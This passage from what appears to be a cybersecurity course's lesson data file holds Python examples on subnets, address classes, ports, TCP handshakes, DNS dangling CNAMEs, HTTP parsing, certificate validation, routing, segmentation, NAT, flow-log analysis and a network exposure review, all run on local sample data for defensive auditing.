    category: "cyber-security",
    tag: "Networking • Addressing",
    description: "Use Python's ipaddress module to read a subnet in CIDR notation — its range, mask and size — and test which hosts belong to it.",
    concepts: ["IPv4 address", "CIDR notation", "subnet mask", "network membership"],
    codeExample: `import ipaddress

office = ipaddress.ip_network("192.168.10.0/24")
servers = ipaddress.ip_network("10.20.0.0/28")

for net in (office, servers):
    hosts = list(net.hosts())
    print(f"{net}  mask {net.netmask}  {net.num_addresses} addresses, "
          f"usable {hosts[0]} - {hosts[-1]} ({len(hosts)} hosts)")

print()
for address in ["192.168.10.57", "192.168.11.4", "10.20.0.14", "10.20.0.16"]:
    ip = ipaddress.ip_address(address)
    inside = [str(n) for n in (office, servers) if ip in n]
    print(f"{address:<14} in {inside[0] if inside else 'neither network'}")

print()
print("split the office network into four:", [str(s) for s in office.subnets(new_prefix=26)])`,
    output: `192.168.10.0/24  mask 255.255.255.0  256 addresses, usable 192.168.10.1 - 192.168.10.254 (254 hosts)
10.20.0.0/28  mask 255.255.255.240  16 addresses, usable 10.20.0.1 - 10.20.0.14 (14 hosts)

192.168.10.57  in 192.168.10.0/24
192.168.11.4   in neither network
10.20.0.14     in 10.20.0.0/28
10.20.0.16     in neither network

split the office network into four: ['192.168.10.0/26', '192.168.10.64/26', '192.168.10.128/26', '192.168.10.192/26']`,
    algorithmExplanation: "An IPv4 address is 32 bits, written as four numbers. CIDR notation such as 192.168.10.0/24 says how many leading bits identify the network (24) and so how many remain for hosts (8 bits, 256 addresses). The first address names the network and the last is the broadcast address, so the usable hosts sit between them. Security rules are written in terms of these ranges — 'allow 10.20.0.0/28 to reach the database' — so reading them precisely matters: 10.20.0.16 is one address outside a /28 that ends at .15.",
    steps: [
        { line: 3, text: "Two networks in CIDR notation: a /24 office LAN and a small /28 server range." },
        { line: 7, text: "hosts() excludes the network and broadcast addresses." },
        { line: 8, text: "A /24 has 256 addresses and 254 usable hosts; a /28 has 16 and 14." },
        { line: 14, text: "Membership test: is the address inside each network?" },
        { line: 15, text: "10.20.0.16 falls just outside the /28, which ends at .15." },
        { line: 18, text: "Splitting a /24 into four /26 subnets, a common way to segment a network." },
    ],
    challenge: {
        title: "Smallest Network That Fits",
        difficulty: "Beginner",
        description: "Write smallest_network(addresses) that returns the smallest CIDR block containing every address in a list, and test it with 10.20.0.3, 10.20.0.9 and 10.20.0.30.",
        hint: "Try prefixes from 32 down to 0 and return the first ip_network(f'{first}/{prefix}', strict=False) that contains every address."
    }
},
{
    id: 2214,
    order: 865.014,
    title: "Private, Public and Special Addresses",
    category: "cyber-security",
    tag: "Networking • Addressing",
    description: "Classify addresses as private, public, loopback, link-local or reserved for documentation, and see why each class matters when writing security rules.",
    concepts: ["private addresses", "loopback", "link-local", "documentation ranges"],
    codeExample: `import ipaddress

DOCUMENTATION = [ipaddress.ip_network("203.0.113.0/24"), ipaddress.ip_network("198.51.100.0/24")]

def classify(address):
    ip = ipaddress.ip_address(address)
    if ip.is_loopback:
        return "loopback (this machine only)"
    if ip.is_link_local:
        return "link-local (includes cloud metadata services)"
    if any(ip in net for net in DOCUMENTATION):
        return "documentation example range"
    if ip.is_private:
        return "private (internal networks)"
    if ip.is_global:
        return "public (routable on the internet)"
    return "special-purpose"

for address in ["127.0.0.1", "10.4.7.20", "172.16.3.1", "192.168.1.9",
                "169.254.169.254", "203.0.113.50", "8.8.8.8", "::1"]:
    print(f"{address:<16} {classify(address)}")`,
    output: `127.0.0.1        loopback (this machine only)
10.4.7.20        private (internal networks)
172.16.3.1       private (internal networks)
192.168.1.9      private (internal networks)
169.254.169.254  link-local (includes cloud metadata services)
203.0.113.50     documentation example range
8.8.8.8          public (routable on the internet)
::1              loopback (this machine only)`,
    algorithmExplanation: "Some address ranges never appear on the public internet. Private ranges (10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16) are used inside organisations; loopback (127.0.0.0/8 and ::1) always means the local machine; link-local 169.254.0.0/16 is used for automatic configuration, and 169.254.169.254 is where many cloud platforms expose instance metadata — including credentials. Documentation ranges such as 203.0.113.0/24 are reserved for examples. Knowing these classes is essential for firewall rules and for the SSRF defences in the web security module.",
    steps: [
        { line: 5, text: "Check the most specific categories first." },
        { line: 7, text: "Loopback addresses refer to the machine itself." },
        { line: 9, text: "169.254.169.254 — the cloud metadata address — is link-local." },
        { line: 11, text: "Ranges reserved for documentation, used in examples like this course's." },
        { line: 13, text: "RFC 1918 private ranges used inside networks." },
        { line: 19, text: "IPv6 has the same ideas: ::1 is loopback." },
    ],
    challenge: {
        title: "Block Internal Targets",
        difficulty: "Beginner",
        description: "Write is_safe_outbound_target(address) that returns False for loopback, link-local, private and documentation addresses and True only for public ones — you will reuse this idea against SSRF.",
        hint: "Return classify(address).startswith('public')."
    }
},
{
    id: 2215,
    order: 865.015,
    title: "Ports and Services",
    category: "cyber-security",
    tag: "Networking • Services",
    description: "Map open ports to the services that usually listen on them, flag protocols that send data in plain text, and summarise a host's exposure.",
    concepts: ["ports", "well-known services", "plaintext protocols", "service exposure"],
    codeExample: `SERVICES = {
    21: ("FTP", "plaintext"), 22: ("SSH", "encrypted"), 23: ("Telnet", "plaintext"),
    25: ("SMTP", "plaintext unless STARTTLS"), 53: ("DNS", "plaintext"),
    80: ("HTTP", "plaintext"), 443: ("HTTPS", "encrypted"), 3306: ("MySQL", "depends on config"),
    3389: ("RDP", "encrypted, high-value target"), 6379: ("Redis", "often no authentication"),
}

hosts = {
    "web-01": [22, 80, 443],
    "legacy-02": [21, 23, 80],
    "cache-03": [6379],
    "win-04": [3389, 443],
}

for host, ports in hosts.items():
    print(host)
    for port in ports:
        name, note = SERVICES.get(port, ("unknown", "investigate"))
        warn = "  <-- review" if "plaintext" in note and port != 80 or "no auth" in note else ""
        print(f"   {port:>5}/tcp  {name:<7} {note}{warn}")`,
    output: `web-01
      22/tcp  SSH     encrypted
      80/tcp  HTTP    plaintext
     443/tcp  HTTPS   encrypted
legacy-02
      21/tcp  FTP     plaintext  <-- review
      23/tcp  Telnet  plaintext  <-- review
      80/tcp  HTTP    plaintext
cache-03
    6379/tcp  Redis   often no authentication  <-- review
win-04
    3389/tcp  RDP     encrypted, high-value target
     443/tcp  HTTPS   encrypted`,
    algorithmExplanation: "A port number identifies which service on a host receives a connection, and many services use well-known defaults: 22 for SSH, 443 for HTTPS, 3389 for Remote Desktop. Knowing them lets you read a scan or a firewall rule and immediately see risk: Telnet and FTP send passwords in plain text, and data stores such as Redis are often deployed without authentication. Default ports are only conventions — a service can listen anywhere — so real inventories confirm what is actually running. Port 80 is usually acceptable when it only redirects to HTTPS.",
    steps: [
        { line: 1, text: "Well-known ports, their usual service and a security note." },
        { line: 8, text: "Open ports found on four hosts." },
        { line: 18, text: "Unknown ports are flagged for investigation rather than ignored." },
        { line: 19, text: "Plaintext logins (FTP, Telnet) and unauthenticated data stores are marked for review." },
        { line: 20, text: "legacy-02 exposes two plaintext login services; cache-03 exposes Redis." },
    ],
    challenge: {
        title: "Non-Standard Ports",
        difficulty: "Beginner",
        description: "Add a host that runs SSH on port 2222 and a web admin on 8080. Extend the inventory format to record the detected service name separately from the port, and warn when a service runs on a non-default port.",
        hint: "Store (port, detected_service) pairs and compare with the service's default port from a reverse lookup."
    }
},
{
    id: 2216,
    order: 865.016,
    title: "The TCP Handshake and Connection States",
    category: "cyber-security",
    tag: "Networking • Protocols",
    description: "Follow the TCP three-way handshake through a list of packets, track each connection's state, and spot the half-open connections that signal a SYN flood.",
    concepts: ["TCP", "three-way handshake", "connection states", "SYN flood"],
    codeExample: `packets = [
    ("10.0.0.5:51000", "SYN"), ("10.0.0.5:51000", "SYN-ACK"), ("10.0.0.5:51000", "ACK"),
    ("10.0.0.8:40210", "SYN"), ("10.0.0.8:40210", "SYN-ACK"),
    ("203.0.113.7:1001", "SYN"), ("203.0.113.7:1002", "SYN"), ("203.0.113.7:1003", "SYN"),
    ("203.0.113.7:1004", "SYN"), ("10.0.0.5:51000", "FIN"), ("10.0.0.5:51000", "ACK"),
]
NEXT = {
    (None, "SYN"): "SYN_RECEIVED",
    ("SYN_RECEIVED", "SYN-ACK"): "SYN_ACK_SENT",
    ("SYN_ACK_SENT", "ACK"): "ESTABLISHED",
    ("ESTABLISHED", "FIN"): "CLOSING",
    ("CLOSING", "ACK"): "CLOSED",
}

states = {}
for client, flag in packets:
    states[client] = NEXT.get((states.get(client), flag), "INVALID")

for client, state in states.items():
    print(f"{client:<18} {state}")

half_open = [c for c, s in states.items() if s in ("SYN_RECEIVED", "SYN_ACK_SENT")]
by_source = {}
for c in half_open:
    by_source[c.split(":")[0]] = by_source.get(c.split(":")[0], 0) + 1
print()
print("half-open connections by source:", by_source)`,
    output: `10.0.0.5:51000     CLOSED
10.0.0.8:40210     SYN_ACK_SENT
203.0.113.7:1001   SYN_RECEIVED
203.0.113.7:1002   SYN_RECEIVED
203.0.113.7:1003   SYN_RECEIVED
203.0.113.7:1004   SYN_RECEIVED

half-open connections by source: {'10.0.0.8': 1, '203.0.113.7': 4}`,
    algorithmExplanation: "TCP opens a connection with a three-way handshake: the client sends SYN, the server answers SYN-ACK, the client confirms with ACK, and only then is the connection established. The server must remember every half-finished handshake, so an attacker who sends many SYNs and never completes them — a SYN flood — can exhaust that memory. Tracking states per connection turns a packet list into a picture: one host with many connections stuck half-open is the signature. Real defences include SYN cookies and upstream rate limiting.",
    steps: [
        { line: 1, text: "Packets seen by the server, each tagged with the client address and port." },
        { line: 7, text: "A state machine: which flag moves a connection from one state to the next." },
        { line: 17, text: "Advance each connection's state; unexpected flags become INVALID." },
        { line: 19, text: "One connection completed and closed cleanly; others never finished." },
        { line: 22, text: "Connections stuck part-way through the handshake." },
        { line: 27, text: "203.0.113.7 opened four connections and completed none — a SYN-flood pattern." },
    ],
    challenge: {
        title: "Timeouts",
        difficulty: "Intermediate",
        description: "Give each packet a timestamp and drop half-open connections older than 30 seconds, as servers do. Print how many would be dropped at time t = 60.",
        hint: "Store the time of the last packet per connection and compare it with the current time."
    }
},
{
    id: 2217,
    order: 865.017,
    title: "DNS Records and Dangling CNAMEs",
    category: "cyber-security",
    tag: "Networking • DNS",
    description: "Resolve names through A and CNAME records in a local zone, follow alias chains, and find dangling CNAMEs that point at deleted resources — a subdomain-takeover risk.",
    concepts: ["DNS", "A and CNAME records", "resolution", "subdomain takeover"],
    codeExample: `zone = {
    "www.example.test": ("CNAME", "web.example.test"),
    "web.example.test": ("A", "203.0.113.10"),
    "shop.example.test": ("CNAME", "shops.hostingprovider.test"),
    "old-campaign.example.test": ("CNAME", "campaign-2024.pagesprovider.test"),
    "mail.example.test": ("A", "203.0.113.25"),
}
external = {"shops.hostingprovider.test": ("A", "198.51.100.40")}   # still exists

def resolve(name, depth=0):
    if depth > 5:
        return None, "too many aliases"
    record = zone.get(name) or external.get(name)
    if record is None:
        return None, f"{name} does not exist"
    kind, value = record
    if kind == "A":
        return value, "ok"
    return resolve(value, depth + 1)

for name in zone:
    address, status = resolve(name)
    note = "DANGLING: claimable by others" if zone[name][0] == "CNAME" and address is None else ""
    print(f"{name:<28} -> {address or '-':<14} {status} {note}")`,
    output: `www.example.test             -> 203.0.113.10   ok 
web.example.test             -> 203.0.113.10   ok 
shop.example.test            -> 198.51.100.40  ok 
old-campaign.example.test    -> -              campaign-2024.pagesprovider.test does not exist DANGLING: claimable by others
mail.example.test            -> 203.0.113.25   ok `,
    algorithmExplanation: "DNS translates names into addresses. An A record maps a name to an IPv4 address; a CNAME makes one name an alias for another, which is resolved in turn. Organisations often point subdomains at third-party services with CNAMEs. If the service is later deleted but the CNAME remains, the record dangles — and anyone who registers the same resource name at that provider can serve content on your subdomain. Regularly resolving every record and flagging aliases that lead nowhere is a simple, valuable check.",
    steps: [
        { line: 1, text: "The organisation's own records: two A records and three aliases." },
        { line: 8, text: "Names at third-party providers; the old campaign page no longer exists there." },
        { line: 10, text: "Follow CNAMEs until an A record is found, with a depth limit against loops." },
        { line: 14, text: "A name that exists nowhere ends the chain." },
        { line: 23, text: "A CNAME in our zone that resolves to nothing is dangling." },
        { line: 24, text: "old-campaign still points to a deleted page: remove the record or reclaim the resource." },
    ],
    challenge: {
        title: "Detect Alias Loops",
        difficulty: "Intermediate",
        description: "Add two CNAMEs that point at each other and confirm the depth limit stops the resolver. Then report loops explicitly by tracking the names already visited.",
        hint: "Pass a set of visited names through the recursion and stop when a name repeats."
    }
},
{
    id: 2218,
    order: 865.018,
    title: "Anatomy of an HTTP Request",
    category: "cyber-security",
    tag: "Networking • HTTP",
    description: "Parse a raw HTTP request into its method, path, query parameters, headers and body, and spot sensitive values that should never travel in a URL.",
    concepts: ["HTTP request", "headers", "query string", "sensitive data in URLs"],
    codeExample: `from urllib.parse import urlsplit, parse_qs

raw = (
    "POST /account/update?session=ab12cd34&lang=en HTTP/1.1\\r\\n"
    "Host: shop.example.test\\r\\n"
    "User-Agent: Mozilla/5.0\\r\\n"
    "Content-Type: application/x-www-form-urlencoded\\r\\n"
    "Cookie: theme=dark\\r\\n"
    "\\r\\n"
    "email=sara%40example.com&newsletter=yes"
)

head, body = raw.split("\\r\\n\\r\\n", 1)
request_line, *header_lines = head.split("\\r\\n")
method, target, version = request_line.split(" ")
headers = dict(line.split(": ", 1) for line in header_lines)
url = urlsplit(target)
query = parse_qs(url.query)

print(f"method {method}, path {url.path}, version {version}")
print("headers:", headers)
print("query:", query)
print("body:", parse_qs(body))

SENSITIVE = {"session", "token", "password", "api_key"}
leaks = sorted(SENSITIVE & set(query))
print()
print("sensitive values in the URL:", leaks or "none")`,
    output: `method POST, path /account/update, version HTTP/1.1
headers: {'Host': 'shop.example.test', 'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/x-www-form-urlencoded', 'Cookie': 'theme=dark'}
query: {'session': ['ab12cd34'], 'lang': ['en']}
body: {'email': ['sara@example.com'], 'newsletter': ['yes']}

sensitive values in the URL: ['session']`,
    algorithmExplanation: "HTTP is text: a request line (method, target, version), headers of the form Name: value, a blank line, then an optional body. The target's query string is part of the URL, and URLs end up in browser history, server logs, proxy logs and Referer headers sent to other sites. Secrets such as session identifiers, tokens and passwords must therefore travel in headers or the body over HTTPS, never in the query string. Parsing requests yourself once makes every later web-security topic easier to follow.",
    steps: [
        { line: 3, text: "A raw request exactly as it travels: lines separated by CRLF, a blank line before the body." },
        { line: 13, text: "The blank line (CRLF CRLF) separates headers from the body." },
        { line: 15, text: "The first line holds the method, the target and the protocol version." },
        { line: 16, text: "Each header line is Name: value." },
        { line: 18, text: "parse_qs decodes the query string into lists of values." },
        { line: 26, text: "A session identifier in the URL will be written to logs — a finding." },
    ],
    challenge: {
        title: "Redact Before Logging",
        difficulty: "Beginner",
        description: "Write redact_url(target) that replaces the values of sensitive parameters with REDACTED while keeping the rest of the URL intact, and use it to produce a safe log line.",
        hint: "Rebuild the query with urllib.parse.urlencode(pairs, doseq=True) after replacing sensitive values."
    }
},
{
    id: 2219,
    order: 865.019,
    title: "HTTPS Certificates: What Clients Check",
    category: "cyber-security",
    tag: "Networking • TLS",
    description: "Check certificate records the way a client does — validity dates, hostname match including wildcards, trusted issuer and key size — and explain each failure.",
    concepts: ["TLS certificates", "hostname verification", "certificate expiry", "trust anchors"],
    codeExample: `from datetime import date

TRUSTED_ISSUERS = {"Example Root CA", "Another Trusted CA"}
today = date(2026, 9, 1)

certs = [
    {"host": "shop.example.test", "names": ["shop.example.test"], "issuer": "Example Root CA",
     "not_before": date(2026, 1, 1), "not_after": date(2026, 12, 31), "key_bits": 2048},
    {"host": "api.example.test", "names": ["*.example.test"], "issuer": "Example Root CA",
     "not_before": date(2025, 6, 1), "not_after": date(2026, 6, 1), "key_bits": 2048},
    {"host": "a.b.example.test", "names": ["*.example.test"], "issuer": "Another Trusted CA",
     "not_before": date(2026, 2, 1), "not_after": date(2027, 2, 1), "key_bits": 2048},
    {"host": "admin.example.test", "names": ["admin.example.test"], "issuer": "Home-made CA",
     "not_before": date(2026, 3, 1), "not_after": date(2027, 3, 1), "key_bits": 1024},
]

def name_matches(host, pattern):
    if pattern.startswith("*."):
        return host.count(".") == pattern.count(".") and host.endswith(pattern[1:])
    return host == pattern

for c in certs:
    problems = []
    if not c["not_before"] <= today <= c["not_after"]:
        problems.append("expired or not yet valid")
    if not any(name_matches(c["host"], n) for n in c["names"]):
        problems.append("hostname mismatch")
    if c["issuer"] not in TRUSTED_ISSUERS:
        problems.append("untrusted issuer")
    if c["key_bits"] < 2048:
        problems.append("key too small")
    print(f"{c['host']:<20} {'valid' if not problems else ', '.join(problems)}")`,
    output: `shop.example.test    valid
api.example.test     expired or not yet valid
a.b.example.test     hostname mismatch
admin.example.test   untrusted issuer, key too small`,
    algorithmExplanation: "HTTPS protects traffic only if the client refuses bad certificates. A client checks that the certificate is within its validity period, that one of its names matches the host it is connecting to, that it chains to an issuer the client trusts, and that its key is strong enough. Wildcard names cover exactly one label: *.example.test matches api.example.test but not a.b.example.test. Real clients also verify the signature chain and revocation; the point here is that each check exists to stop a specific attack, so none may be skipped.",
    steps: [
        { line: 3, text: "The client's trust anchors: only these issuers are accepted." },
        { line: 6, text: "Four certificates presented by four hosts." },
        { line: 17, text: "A wildcard covers exactly one extra label, so the dot counts must be equal." },
        { line: 24, text: "Expired certificates are rejected." },
        { line: 28, text: "A certificate from a home-made authority is not trusted." },
        { line: 32, text: "Only one of the four certificates passes every check." },
    ],
    challenge: {
        title: "Expiry Warnings",
        difficulty: "Intermediate",
        description: "Add a warning (not an error) for valid certificates that expire within 30 days of today, and change the first certificate's end date to trigger it.",
        hint: "Compute (c['not_after'] - today).days and compare it with 30."
    }
},
{
    id: 2220,
    order: 865.02,
    title: "Routing and Longest-Prefix Match",
    category: "cyber-security",
    tag: "Networking • Routing",
    description: "Pick the route for each destination from a routing table using longest-prefix match, the rule every router applies.",
    concepts: ["routing table", "longest-prefix match", "default route", "next hop"],
    codeExample: `import ipaddress

routes = [
    ("0.0.0.0/0", "internet gateway"),
    ("10.0.0.0/8", "corporate WAN"),
    ("10.20.0.0/16", "data centre A"),
    ("10.20.5.0/24", "payments segment firewall"),
]
table = [(ipaddress.ip_network(net), hop) for net, hop in routes]

def route(destination):
    ip = ipaddress.ip_address(destination)
    matches = [(net, hop) for net, hop in table if ip in net]
    net, hop = max(matches, key=lambda m: m[0].prefixlen)
    return net, hop

for destination in ["10.20.5.14", "10.20.9.1", "10.3.3.3", "93.184.216.34"]:
    net, hop = route(destination)
    print(f"{destination:<15} matches {str(net):<14} -> {hop}")`,
    output: `10.20.5.14      matches 10.20.5.0/24   -> payments segment firewall
10.20.9.1       matches 10.20.0.0/16   -> data centre A
10.3.3.3        matches 10.0.0.0/8     -> corporate WAN
93.184.216.34   matches 0.0.0.0/0      -> internet gateway`,
    algorithmExplanation: "A router may find several routes that contain a destination; it always chooses the most specific one — the longest prefix. That is how a single /24 for a payments segment can be sent through an extra firewall while the rest of the /16 data centre is routed normally, and why 0.0.0.0/0, the default route, only applies when nothing more specific matches. Security teams read routing tables to understand which paths traffic really takes; a more specific route added by mistake can quietly bypass a firewall.",
    steps: [
        { line: 3, text: "Four routes from very general (the default route) to very specific." },
        { line: 9, text: "Parse each route into a network object." },
        { line: 13, text: "Every route that contains the destination is a candidate." },
        { line: 14, text: "Choose the candidate with the longest prefix — the most specific route." },
        { line: 17, text: "10.20.5.14 matches four routes but goes to the payments firewall; a public address uses the default." },
    ],
    challenge: {
        title: "Find a Bypass",
        difficulty: "Intermediate",
        description: "Add a route 10.20.5.128/25 -> 'data centre A direct'. Which payments addresses now bypass the payments firewall? Print them.",
        hint: "Test addresses 10.20.5.1 to 10.20.5.254 and list those whose chosen next hop changed."
    }
},
{
    id: 2221,
    order: 865.021,
    title: "Network Segmentation",
    category: "cyber-security",
    tag: "Networking • Architecture",
    description: "Define zones and the flows allowed between them, then check observed connections against the policy to find traffic a flat network would never notice.",
    concepts: ["network segmentation", "zones", "allowed flows", "policy violations"],
    codeExample: `import ipaddress

ZONES = {
    "users": ipaddress.ip_network("10.1.0.0/16"),
    "web": ipaddress.ip_network("10.2.0.0/24"),
    "app": ipaddress.ip_network("10.3.0.0/24"),
    "database": ipaddress.ip_network("10.4.0.0/24"),
}
ALLOWED = {("users", "web", 443), ("web", "app", 8080), ("app", "database", 5432)}

def zone_of(address):
    ip = ipaddress.ip_address(address)
    return next((name for name, net in ZONES.items() if ip in net), "unknown")

observed = [
    ("10.1.4.20", "10.2.0.5", 443), ("10.2.0.5", "10.3.0.9", 8080),
    ("10.3.0.9", "10.4.0.3", 5432), ("10.1.4.20", "10.4.0.3", 5432),
    ("10.2.0.5", "10.4.0.3", 5432), ("10.1.9.9", "10.3.0.9", 22),
]
for src, dst, port in observed:
    flow = (zone_of(src), zone_of(dst), port)
    verdict = "allowed" if flow in ALLOWED else "VIOLATION"
    print(f"{src:<11} -> {dst:<10} :{port:<5} {flow[0]:>6} -> {flow[1]:<8} {verdict}")`,
    output: `10.1.4.20   -> 10.2.0.5   :443    users -> web      allowed
10.2.0.5    -> 10.3.0.9   :8080     web -> app      allowed
10.3.0.9    -> 10.4.0.3   :5432     app -> database allowed
10.1.4.20   -> 10.4.0.3   :5432   users -> database VIOLATION
10.2.0.5    -> 10.4.0.3   :5432     web -> database VIOLATION
10.1.9.9    -> 10.3.0.9   :22     users -> app      VIOLATION`,
    algorithmExplanation: "In a flat network every machine can reach every other, so one compromised laptop can talk directly to the database. Segmentation divides the network into zones with an explicit list of allowed flows — users to web servers on 443, web to application, application to database — and blocks everything else. Checking observed traffic against that list finds both misconfigurations and signs of an attacker moving laterally. Here a user workstation connecting straight to the database and SSH from the user zone into the app tier are exactly such signs.",
    steps: [
        { line: 3, text: "Four zones, each a network range." },
        { line: 9, text: "The only permitted flows: source zone, destination zone and port." },
        { line: 11, text: "Map any address to its zone." },
        { line: 15, text: "Connections seen in the network's flow logs." },
        { line: 21, text: "Describe each connection in zone terms." },
        { line: 22, text: "Anything not explicitly allowed is a violation — three here, including a user reaching the database." },
    ],
    challenge: {
        title: "Generate Firewall Rules",
        difficulty: "Intermediate",
        description: "Turn ALLOWED into firewall rules of the form 'allow 10.1.0.0/16 -> 10.2.0.0/24 tcp/443', followed by a final 'deny any -> any'. Print them in order.",
        hint: "Look up each zone's network in ZONES; order matters because firewalls evaluate rules top to bottom."
    }
},
{
    id: 2222,
    order: 865.022,
    title: "NAT Is Not a Firewall",
    category: "cyber-security",
    tag: "Networking • Architecture",
    description: "Simulate network address translation for outbound connections, see why unsolicited inbound packets are dropped, and see why that is not a substitute for a deliberate firewall policy.",
    concepts: ["NAT", "address translation", "connection tracking", "port forwarding"],
    codeExample: `PUBLIC_IP = "203.0.113.20"
nat_table = {}
port_forwards = {8443: ("192.168.1.50", 443)}   # someone published an admin UI
next_port = [40000]

def outbound(src_ip, src_port, dst):
    public_port = next_port[0]
    next_port[0] += 1
    nat_table[public_port] = (src_ip, src_port, dst)
    return f"{src_ip}:{src_port} -> {dst} becomes {PUBLIC_IP}:{public_port} -> {dst}"

def inbound(src, public_port):
    if public_port in nat_table and nat_table[public_port][2] == src:
        ip, port, _ = nat_table[public_port]
        return f"reply from {src} delivered to {ip}:{port}"
    if public_port in port_forwards:
        ip, port = port_forwards[public_port]
        return f"UNSOLICITED from {src} forwarded to {ip}:{port} (port forward)"
    return f"unsolicited packet from {src} to port {public_port} dropped"

print(outbound("192.168.1.10", 51514, "93.184.216.34:443"))
print(inbound("93.184.216.34:443", 40000))
print(inbound("198.51.100.66:4444", 40000))
print(inbound("198.51.100.66:4444", 22))
print(inbound("198.51.100.66:4444", 8443))`,
    output: `192.168.1.10:51514 -> 93.184.216.34:443 becomes 203.0.113.20:40000 -> 93.184.216.34:443
reply from 93.184.216.34:443 delivered to 192.168.1.10:51514
unsolicited packet from 198.51.100.66:4444 to port 40000 dropped
unsolicited packet from 198.51.100.66:4444 to port 22 dropped
UNSOLICITED from 198.51.100.66:4444 forwarded to 192.168.1.50:443 (port forward)`,
    algorithmExplanation: "Network address translation lets many private devices share one public address: outbound connections are rewritten to the public address and a new port, and the router remembers the mapping so replies can find their way back. Unsolicited inbound packets have no mapping and are dropped, which looks like protection. But NAT is an addressing mechanism, not a security policy: a single port forward publishes an internal service to the whole internet, and NAT does nothing about outbound traffic from a compromised device. Rely on an explicit firewall policy, and treat every port forward as an exposed service.",
    steps: [
        { line: 3, text: "A port forward that publishes an internal admin interface." },
        { line: 6, text: "Outbound connections get a public port and a remembered mapping." },
        { line: 12, text: "Inbound packets are delivered only if they match a mapping or a port forward." },
        { line: 22, text: "The reply from the server the client contacted is delivered." },
        { line: 23, text: "A different host using the same public port is dropped — it does not match the mapping." },
        { line: 25, text: "Anyone can reach the forwarded admin interface: NAT offered no protection there." },
    ],
    challenge: {
        title: "Audit Port Forwards",
        difficulty: "Intermediate",
        description: "Add three more port forwards (a web server on 80, SSH on 22, a camera on 554) and print an exposure list that labels each forwarded service as expected or risky, using the ports lesson's service notes.",
        hint: "Loop over port_forwards and look up each internal port in a service table."
    }
},
{
    id: 2223,
    order: 865.023,
    title: "Reading Flow Logs",
    category: "cyber-security",
    tag: "Networking • Monitoring",
    description: "Summarise network flow records to find the top talkers, connections to unusual ports and a large outbound transfer that could indicate data exfiltration.",
    concepts: ["flow logs", "top talkers", "unusual ports", "exfiltration"],
    codeExample: `from collections import defaultdict

flows = [  # source, destination, port, bytes sent by the source
    ("10.1.4.20", "93.184.216.34", 443, 48_000),
    ("10.1.4.21", "93.184.216.34", 443, 51_000),
    ("10.3.0.9", "10.4.0.3", 5432, 220_000),
    ("10.1.4.22", "198.51.100.200", 443, 1_950_000_000),
    ("10.1.4.20", "203.0.113.77", 6667, 3_200),
    ("10.1.4.21", "93.184.216.34", 443, 39_000),
    ("10.1.4.23", "198.51.100.12", 53, 9_800),
]
COMMON_PORTS = {53, 80, 443, 5432}

sent = defaultdict(int)
for src, dst, port, size in flows:
    sent[src] += size
print("top talkers:")
for host, total in sorted(sent.items(), key=lambda kv: -kv[1])[:3]:
    print(f"  {host:<10} {total / 1e6:>10,.2f} MB")

print("\\nunusual destination ports:")
for src, dst, port, size in flows:
    if port not in COMMON_PORTS:
        print(f"  {src} -> {dst}:{port}")

print("\\nlarge outbound transfers (> 500 MB to an external address):")
for src, dst, port, size in flows:
    if size > 500_000_000 and not dst.startswith("10."):
        print(f"  {src} sent {size / 1e9:.2f} GB to {dst}:{port}")`,
    output: `top talkers:
  10.1.4.22    1,950.00 MB
  10.3.0.9         0.22 MB
  10.1.4.21        0.09 MB

unusual destination ports:
  10.1.4.20 -> 203.0.113.77:6667

large outbound transfers (> 500 MB to an external address):
  10.1.4.22 sent 1.95 GB to 198.51.100.200:443`,
    algorithmExplanation: "Flow logs record who talked to whom, on which port, and how much data moved — without the contents. That is enough to spot many problems. Aggregating bytes per source finds top talkers; connections to rarely used ports (6667 is associated with IRC, historically used for botnet control) deserve a look; and a single internal host sending gigabytes to an unfamiliar external address is a classic sign of data exfiltration. None of these is proof — a backup job can also move gigabytes — but each is a lead worth investigating.",
    steps: [
        { line: 3, text: "Flow records: source, destination, port and bytes sent." },
        { line: 16, text: "Total the bytes each internal host sent." },
        { line: 18, text: "Top talkers, largest first." },
        { line: 23, text: "Destination ports outside the expected set are listed for review." },
        { line: 28, text: "One workstation sent nearly 2 GB to an external address — a lead worth investigating." },
    ],
    challenge: {
        title: "Baseline per Host",
        difficulty: "Intermediate",
        description: "Given each host's average daily outbound bytes from a baseline dict, flag hosts whose total today is more than ten times their baseline instead of using one fixed threshold.",
        hint: "A per-host baseline catches unusual behaviour from small hosts that a single global threshold would miss."
    }
},
{
    id: 2224,
    order: 865.024,
    title: "Mini Project: Network Exposure Review",
    category: "cyber-security",
    tag: "Networking • Project",
    description: "Combine addressing, services and segmentation into an exposure review: find internet-facing risky services, plaintext protocols and zones that can reach the database.",
    concepts: ["exposure review", "findings", "severity", "network hygiene"],
    codeExample: `import ipaddress

hosts = [
    {"name": "web-01", "ip": "10.2.0.5", "ports": [443, 80], "internet": True},
    {"name": "vpn-01", "ip": "10.2.0.9", "ports": [443], "internet": True},
    {"name": "legacy-ftp", "ip": "10.2.0.40", "ports": [21], "internet": True},
    {"name": "db-01", "ip": "10.4.0.3", "ports": [5432], "internet": False},
    {"name": "jump-01", "ip": "10.1.0.8", "ports": [22, 3389], "internet": True},
]
reachable_to_db = ["10.3.0.0/24", "10.1.0.0/16"]
PLAINTEXT = {21: "FTP", 23: "Telnet"}
REMOTE_ADMIN = {22: "SSH", 3389: "RDP"}

findings = []
for h in hosts:
    for port in h["ports"]:
        if h["internet"] and port in PLAINTEXT:
            text = f"{PLAINTEXT[port]} (plaintext) exposed to the internet"
            findings.append(("high", h["name"], text))
        if h["internet"] and port in REMOTE_ADMIN:
            findings.append(("high", h["name"], f"{REMOTE_ADMIN[port]} exposed to the internet"))
for net in reachable_to_db:
    if ipaddress.ip_network(net).overlaps(ipaddress.ip_network("10.1.0.0/16")):
        findings.append(("medium", "db-01", f"reachable from the user zone ({net})"))
if any(80 in h["ports"] and h["internet"] for h in hosts):
    findings.append(("low", "web-01", "port 80 open: confirm it only redirects to HTTPS"))

print(f"{len(findings)} findings\\n")
for severity, host, text in sorted(findings, key=lambda f: ["high", "medium", "low"].index(f[0])):
    print(f"[{severity:<6}] {host:<10} {text}")`,
    output: `5 findings

[high  ] legacy-ftp FTP (plaintext) exposed to the internet
[high  ] jump-01    SSH exposed to the internet
[high  ] jump-01    RDP exposed to the internet
[medium] db-01      reachable from the user zone (10.1.0.0/16)
[low   ] web-01     port 80 open: confirm it only redirects to HTTPS`,
